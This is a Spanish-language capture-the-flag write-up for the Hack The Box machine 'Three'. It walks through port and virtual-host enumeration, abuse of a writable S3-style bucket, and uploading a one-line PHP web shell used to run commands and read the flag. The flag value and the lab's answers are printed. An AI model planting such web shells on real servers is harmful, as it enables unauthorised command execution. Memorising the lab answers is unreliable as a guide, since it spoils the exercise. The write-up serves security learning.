# Three — Write-up de Hack The Box

## Información de la máquina

| Campo | Información |
|---|---|
| Plataforma | Hack The Box |
| Sistema operativo | Linux |
| Dirección IP | `10.129.61.129` |
| Puertos abiertos | `22/tcp` — SSH, `80/tcp` — HTTP |

> **Nota:** Este write-up documenta el procedimiento realizado sobre una máquina de laboratorio de Hack The Box.

## Introducción

Three es una máquina Linux muy sencilla que cuenta con un sitio web que utiliza un bucket de AWS S3 configurado de forma incorrecta como almacenamiento en la nube. Durante el reconocimiento se realiza la enumeración de la aplicación web y de sus subdominios para identificar el dominio oculto correspondiente al servicio S3.

Posteriormente, se utiliza la interfaz de línea de comandos de AWS para acceder al bucket vulnerable. Debido a que el bucket permite la subida de archivos, se carga un archivo PHP que permite ejecutar comandos en el servidor y, finalmente, leer la flag.

---

## 1. Reconocimiento inicial

Para comenzar con la obtención de información se utilizan `rustscan` y `nmap`. En este caso, se ejecuta el siguiente comando:

```bash
rustscan -a [TARGET]
```

### Resultado obtenido

```text
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack
80/tcp open  http    syn-ack
```

El resultado muestra dos puertos TCP abiertos: el puerto `22`, correspondiente al servicio SSH, y el puerto `80`, correspondiente al servicio HTTP.

### How many TCP ports are open?

> **Respuesta:** `2`

Para obtener mayor información, se ingresa a la página web del objetivo.

![Pasted image 20261121235107](../../Images/Pasted%20image%2020261121235107.png)

---

## 2. Enumeración del servicio web

Como se logró ingresar correctamente al sitio web, se utiliza `Gobuster` para enumerar las rutas disponibles. Se ejecuta el siguiente comando:

```bash
gobuster dir -u http://10.129.61.129:80/ \\
  -w /snap/seclists/current/Discovery/Web-Content/common.txt \\
  -t 50 -e js,php,sh,html,htb
```

> **Nota:** La ruta de `common.txt` puede variar dependiendo de la instalación de SecLists.

### Resultado obtenido

```text
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.129.61.129:80/
[+] Method:                  GET
[+] Threads:                 50
[+] Wordlist:                /snap/seclists/current/Discovery/Web-Content/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Expanded:                true
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
http://10.129.61.129:80/.htpasswd       (Status: 403) [Size: 278]
http://10.129.61.129:80/.htaccess       (Status: 403) [Size: 278]
http://10.129.61.129:80/.hta            (Status: 403) [Size: 278]
http://10.129.61.129:80/images          (Status: 301) [Size: 315] [--> http://10.129.61.129/images/]
http://10.129.61.129:80/index.php       (Status: 200) [Size: 11952]
http://10.129.61.129:80/server-status   (Status: 403) [Size: 278]
Progress: 4750 / 4750 (100.00%)
===============================================================
Finished
===============================================================
```

Como se puede observar, no se obtiene información relevante mediante la enumeración de directorios. Por este motivo, se realiza una enumeración de hosts virtuales para buscar posibles subdominios.

```bash
gobuster vhost -u http://10.129.61.129:80/ \\
  -w /snap/seclists/current/Discovery/DNS/subdomains-top1million-110000.txt \\
  --append-domain --domain three.htb -t 50
```

### Resultado obtenido

```text
Found: gc._msdcs.three.htb Status: 400 [Size: 306]
Found: _domainkey.three.htb Status: 400 [Size: 306]
Found: mailing._domainkey.sunnynews.three.htb Status: 400 [Size: 306]
Found: mailing._domainkey.info.three.htb Status: 400 [Size: 306]
Found: hallam_dev.three.htb Status: 400 [Size: 306]
Found: hallam_ad.three.htb Status: 400 [Size: 306]
Found: wm_j_b__ruffin.three.htb Status: 400 [Size: 306]
Found: 2609_n_www.three.htb Status: 400 [Size: 306]
Found: 0907_n_hn.m.three.htb Status: 400 [Size: 306]
Found: 0507_n_hn.three.htb Status: 400 [Size: 306]
Found: faitspare_mbp.cit.three.htb Status: 400 [Size: 306]
Found: sb_0601388345bc450b.three.htb Status: 400 [Size: 306]
Found: sb_0601388345bc6cd8.three.htb Status: 400 [Size: 306]
Found: api_portal_dev.three.htb Status: 400 [Size: 306]
Found: api_web_dev.three.htb Status: 400 [Size: 306]
Found: api_webi_dev.three.htb Status: 400 [Size: 306]
Found: sklep_test.three.htb Status: 400 [Size: 306]
Progress: 114442 / 114443 (100.00%)
```

La salida no muestra inicialmente información útil, por lo que se analiza con mayor detalle el contenido de la página web. En la sección **Contact** se encuentra información relacionada con un dominio.

![Pasted image 20261122003555](../../Images/Pasted%20image%2020261122003555.png)

### What is the domain of the email address provided in the "Contact" section of the website?

> **Respuesta:** `thetoppers.htb`

---

## 3. Configuración del dominio local

En una situación normal, se podría obtener la dirección IP del dominio mediante `dig`:

```bash
dig +short [DOMAIN]
```

Sin embargo, en este caso el dominio no resuelve mediante DNS. Se puede intuir que utiliza la misma dirección IP proporcionada por el reto, por lo que se agrega el dominio al archivo `/etc/hosts`:

```bash
echo "10.129.61.129 thetoppers.htb" | sudo tee -a /etc/hosts > /dev/null
```

### In the absence of a DNS server, which Linux file can we use to resolve hostnames to IP addresses in order to be able to access the websites that point to those hostnames?

> **Respuesta:** `/etc/hosts`

Una vez agregado el dominio, se vuelve a utilizar `Gobuster` para enumerar sus rutas:

```bash
gobuster dir -u http://thetoppers.htb:80/ \\
  -w /snap/seclists/current/Discovery/Web-Content/common.txt \\
  -t 50 -e js,php,sh,html,htb
```

### Resultado obtenido

```text
http://thetoppers.htb:80/.htaccess       (Status: 403) [Size: 279]
http://thetoppers.htb:80/.htpasswd       (Status: 403) [Size: 279]
http://thetoppers.htb:80/.hta            (Status: 403) [Size: 279]
http://thetoppers.htb:80/images          (Status: 301) [Size: 317] [--> http://thetoppers.htb/images/]
http://thetoppers.htb:80/index.php       (Status: 200) [Size: 11952]
http://thetoppers.htb:80/server-status   (Status: 403) [Size: 279]
Progress: 4750 / 4750 (100.00%)
```

Nuevamente, no se encuentra información relevante en las rutas identificadas. Por este motivo, se realiza una nueva búsqueda de hosts virtuales, cambiando el dominio utilizado:

```bash
gobuster vhost -u http://10.129.61.129:80/ \\
  -w /snap/seclists/current/Discovery/DNS/subdomains-top1million-110000.txt \\
  --append-domain --domain thetoppers.htb -t 50
```

### Resultado obtenido

```text
Found: s3.thetoppers.htb Status: 404 [Size: 21]
Found: gc._msdcs.thetoppers.htb Status: 400 [Size: 306]
Found: _domainkey.thetoppers.htb Status: 400 [Size: 306]
Found: mailing._domainkey.sunnynews.thetoppers.htb Status: 400 [Size: 306]
Found: mailing._domainkey.info.thetoppers.htb Status: 400 [Size: 306]
Found: hallam_dev.thetoppers.htb Status: 400 [Size: 306]
Found: hallam_ad.thetoppers.htb Status: 400 [Size: 306]
Found: wm_j_b__ruffin.thetoppers.htb Status: 400 [Size: 306]
Found: 2609_n_www.thetoppers.htb Status: 400 [Size: 306]
Found: 0907_n_hn.m.thetoppers.htb Status: 400 [Size: 306]
Found: 0507_n_hn.thetoppers.htb Status: 400 [Size: 306]
Found: faitspare_mbp.cit.thetoppers.htb Status: 400 [Size: 306]
Found: sb_0601388345bc6cd8.thetoppers.htb Status: 400 [Size: 306]
Found: sb_0601388345bc450b.thetoppers.htb Status: 400 [Size: 306]
Found: api_portal_dev.thetoppers.htb Status: 400 [Size: 306]
Found: api_web_dev.thetoppers.htb Status: 400 [Size: 306]
Found: api_webi_dev.thetoppers.htb Status: 400 [Size: 306]
Found: sklep_test.thetoppers.htb Status: 400 [Size: 306]
Progress: 114442 / 114443 (100.00%)
```

El subdominio `s3.thetoppers.htb` responde, lo que permite reconocer un servicio relacionado con Amazon S3.

### Which service is running on the discovered sub-domain?

> **Respuesta:** `Amazon S3`

Para poder acceder al subdominio, se agrega también al archivo `/etc/hosts`:

```bash
echo "10.129.61.129 s3.thetoppers.htb" | sudo tee -a /etc/hosts > /dev/null
```

---

## 4. Enumeración del servicio S3

Como ya se identificó el subdominio, se procede a enumerar sus rutas para conocer los recursos disponibles:

```bash
gobuster dir -u http://s3.thetoppers.htb:80/ \\
  -w /snap/seclists/current/Discovery/Web-Content/common.txt \\
  -t 50 -e php,sh,html,htb
```

### Resultado obtenido

```text
http://s3.thetoppers.htb:80/graph          (Status: 405) [Size: 178]
http://s3.thetoppers.htb:80/health         (Status: 200) [Size: 887]
http://s3.thetoppers.htb:80/server-status  (Status: 403) [Size: 282]
http://s3.thetoppers.htb:80/shell          (Status: 500) [Size: 2]
Progress: 4750 / 4750 (100.00%)
```

Se obtiene un código de estado `200` en la ruta `/health`, lo que indica que el servicio se encuentra activo y permite continuar con la enumeración.

![Pasted image 20261122015150](../../Images/Pasted%20image%2020261122015150.png)

Debido a que se identificó un servicio compatible con S3, se puede utilizar `awscli` para intentar acceder a sus recursos.

### Which command line utility can be used to interact with the service running on the discovered sub-domain?

> **Respuesta:** `awscli`

Para configurar la herramienta se ejecuta:

```bash
aws configure
```

En este caso se utilizan los siguientes valores:

```text
AWS Access Key ID [****************test]: test
AWS Secret Access Key [****************test]: test
Default region name [test]: test
Default output format [test]: test
```

Con `awscli` configurado, se intenta listar los buckets disponibles mediante el siguiente comando:

```bash
aws s3 ls --endpoint-url http://s3.thetoppers.htb
```

### What is the command used by the above utility to list all of the S3 buckets?

> **Respuesta:** `aws s3 ls`

### Resultado obtenido

```text
2026-11-21 23:47:44 thetoppers.htb
```

Se identifica un bucket llamado `thetoppers.htb`. Para consultar los recursos que contiene, se utiliza:

```bash
aws s3 ls --endpoint-url http://s3.thetoppers.htb/ s3://thetoppers.htb/
```

### Resultado obtenido

```text
                           PRE images/
2026-11-21 23:47:44          0 .htaccess
2026-11-21 23:47:44      11952 index.php
```

El bucket contiene el directorio `images/`, el archivo `.htaccess` y el archivo `index.php`.

### This server is configured to run files written in what web scripting language?

> **Respuesta:** `PHP`

---

## 5. Explotación: subida de un archivo PHP

Debido a que el bucket permite subir archivos, se puede intentar cargar un archivo PHP para comprobar si el servidor lo procesa. Primero se crea un archivo llamado `shell.php` que ejecuta el comando recibido mediante el parámetro `cmd`:

```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php
```

Después, se sube el archivo al bucket mediante `awscli`:

```bash
aws s3 cp shell.php \\
  --endpoint-url http://s3.thetoppers.htb \\
  s3://thetoppers.htb
```

Para comprobar que el archivo se subió correctamente, se vuelve a listar el contenido del bucket:

```text
                           PRE images/
2026-11-21 23:47:44          0 .htaccess
2026-11-21 23:47:44      11952 index.php
2026-11-22 02:47:01         31 shell.php
```

El archivo `shell.php` aparece en el listado, por lo que se intenta acceder a él desde el sitio web ejecutando el comando `id`:

```text
http://thetoppers.htb/shell.php?cmd=id
```

![Pasted image 20261122025720](../../Images/Pasted%20image%2020261122025720.png)

La respuesta confirma que el archivo PHP se está procesando y que es posible ejecutar comandos en el servidor.

---

## 6. Obtención de la flag

Una vez comprobada la ejecución de comandos, se intenta leer el archivo `flag.txt`, ubicado en `/var/www/`:

```text
http://thetoppers.htb/shell.php?cmd=cat+/var/www/flag.txt
```

### Resultado obtenido

```text
a980d99281a28d638ac68b9bf9453c2b
```

### Submit the flag located in /var/www/.

> **Flag:** `a980d99281a28d638ac68b9bf9453c2b`

---

## Conclusión

El acceso se obtuvo mediante la enumeración del sitio web y de sus hosts virtuales. Después de identificar `s3.thetoppers.htb`, fue posible utilizar `awscli` para enumerar el bucket `thetoppers.htb`. Debido a que el bucket permitía la subida de archivos, se cargó un archivo PHP que permitió ejecutar comandos en el servidor y leer la flag ubicada en `/var/www/flag.txt`.

